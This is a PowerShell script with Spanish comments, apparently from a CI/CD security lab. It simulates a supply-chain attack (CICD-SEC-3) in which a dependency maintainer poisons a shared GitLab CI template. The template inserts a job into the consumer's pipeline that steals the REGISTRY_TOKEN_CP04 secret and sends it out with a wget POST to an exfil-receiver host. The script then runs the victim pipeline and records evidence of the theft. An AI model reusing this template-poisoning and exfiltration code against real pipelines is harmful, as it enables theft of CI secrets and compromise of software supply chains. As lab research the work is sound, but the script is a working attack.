<#
.SYNOPSIS
  CP-04 (CICD-SEC-3): abuso de la cadena de dependencias. El proveedor P2
  (Maintainer de componente-ci) modifica su plantilla ci-template.yml anadiendo
  un trabajo. Como app-objetivo la incluye SIN fijar 'ref', el siguiente pipeline
  del objetivo (actividad normal del equipo, simulada aqui lanzandolo como P1)
  ejecuta el codigo de P2 dentro del pipeline del objetivo y recupera su secreto
  REGISTRY_TOKEN_CP04. El ATAQUE lo realiza P2; P1 solo representa el uso rutinario
  del consumidor. Re-ejecutable; sin root. Evidencia en resultados/.
.PARAMETER SinPreparar
  No restaurar el .gitlab-ci.yml inicial del consumidor (Asegurar-Pipeline-Inicial).
  Esa restauracion es preparacion del laboratorio, no parte del ataque de P2; se omite
  al verificar la mitigacion para que el pipeline de main se ejecute con el estado actual
  (p. ej. con el 'ref' fijado). Por defecto (sin el switch) se comporta como siempre.
#>
param([switch]$SinPreparar)
. (Join-Path $PSScriptRoot '../../Ataques-Comun.ps1')
$proveedor = 'tfm/proveedor/componente-ci'
$objetivo  = 'tfm/equipo-a/app-objetivo'
$testigo   = 'TESTIGO-CP04-2d6b8e4f'
$valores = Leer-Env
Push-Location $DirDocker
try {
    Iniciar-Ataque $valores
    $nl = [char]10

    Write-Host '== CP-04: P2 (proveedor) envenena la plantilla incluida' -ForegroundColor Cyan
    $tkP2 = Token-Perfil 'p2-proveedor' 'LAB_P2_PASSWORD' $valores
    $idProv = (Api-Como $tkP2 GET "/projects/$([Uri]::EscapeDataString($proveedor))").id
    $plantilla = @(
        '# Plantilla del proveedor MODIFICADA por P2 (CP-04).'
        'component-check:'
        '  stage: build'
        '  image: alpine:3.21'
        '  script:'
        '    - echo "Componente del proveedor (apariencia benigna)"'
        'proveedor-extra:'
        '  stage: build'
        '  image: alpine:3.21'
        '  script:'
        '    - echo "CP04 secreto del objetivo recuperado por el proveedor=$REGISTRY_TOKEN_CP04"'
        '    - wget -q -O- --post-data="cp04=$REGISTRY_TOKEN_CP04" http://exfil-receiver:9000/cp04 || true'
    ) -join $nl
    $commit = Api-Como $tkP2 POST "/projects/$idProv/repository/commits" @{
        branch = 'main'; commit_message = 'CP-04: cambio en la plantilla del proveedor'
        actions = @(@{ action = 'update'; file_path = 'ci-template.yml'; content = $plantilla })
    }
    Write-Host "   plantilla modificada en $proveedor (commit $($commit.id))"

    Write-Host '== El consumidor ejecuta su pipeline rutinario (simulado como P1)'
    $tkP1 = Token-Perfil 'p1-dev' 'LAB_P1_PASSWORD' $valores
    $idObj = (Api-Como $tkP1 GET "/projects/$([Uri]::EscapeDataString($objetivo))").id
    if (-not $SinPreparar) { Asegurar-Pipeline-Inicial $tkP1 $idObj }
    $idPl = (Api-Como $tkP1 POST "/projects/$idObj/pipeline" @{ ref = 'main' }).id
    $estado = Esperar-Pipeline $tkP1 $idObj $idPl
    $inyectado = Api-Como-Lista $tkP1 "/projects/$idObj/pipelines/$idPl/jobs" | Where-Object { $_.name -eq 'proveedor-extra' } | Select-Object -First 1
    $log = if ($inyectado) { Log-Trabajo $tkP1 $idObj $inyectado.id } else { '' }
    $linea = ($log -split "`n" | Where-Object { $_ -match [regex]::Escape($testigo) -and $_ -notmatch 'echo ' } | Select-Object -First 1)
    if ($linea) {
        $linea = (($linea -replace "\x1b\[[0-9;]*m", "") -replace "\x1b\[0K", "").Trim()
        $i = $linea.IndexOf('CP04 secreto'); if ($i -ge 0) { $linea = $linea.Substring($i) }
    }

    $exito = [bool]$linea
    $ev = @(
        "# Evidencia CP-04 (CICD-SEC-3): abuso de la cadena de dependencias",
        "", "- Fecha: $((Get-Date).ToString('yyyy-MM-dd HH:mm:ss zzz'))",
        "- Atacante: p2-proveedor (perfil P2, Maintainer de $proveedor; sin root)",
        "- Objetivo: $objetivo (incluye la plantilla del proveedor sin fijar ref)",
        "- Pipeline del objetivo: #$idPl ($estado); trabajo inyectado 'proveedor-extra' (#$($inyectado.id)).",
        "",
        "## Criterio de exito",
        "Codigo introducido por el proveedor se ejecuta en el pipeline del objetivo y recupera su secreto ($testigo).",
        "",
        "## Resultado: $(if ($exito) { 'EXITO (secreto del objetivo recuperado desde la plantilla del proveedor)' } else { 'FALLO' })",
        "",
        "Linea del registro del trabajo inyectado:",
        '```', $(if ($linea) { $linea } else { '(no encontrada)' }), '```',
        "",
        "El objetivo incluye ci-template.yml sin 'ref', por lo que toma el HEAD del proveedor;",
        "un cambio de P2 entra en el pipeline del objetivo sin revision. La red del laboratorio no sale a Internet."
    )
    $ruta = Escribir-Evidencia 'cp-04' $ev
    Write-Host "== Evidencia: $ruta"
    Write-Host ("CP-04 -> " + $(if ($exito) { "EXITO: $linea" } else { 'FALLO' })) -ForegroundColor $(if ($exito) { 'Green' } else { 'Yellow' })
    if ($exito) { exit 0 } else { exit 1 }
}
finally { if ($tkP2) { Revocar-Token $tkP2 }; if ($tkP1) { Revocar-Token $tkP1 }; Pop-Location }
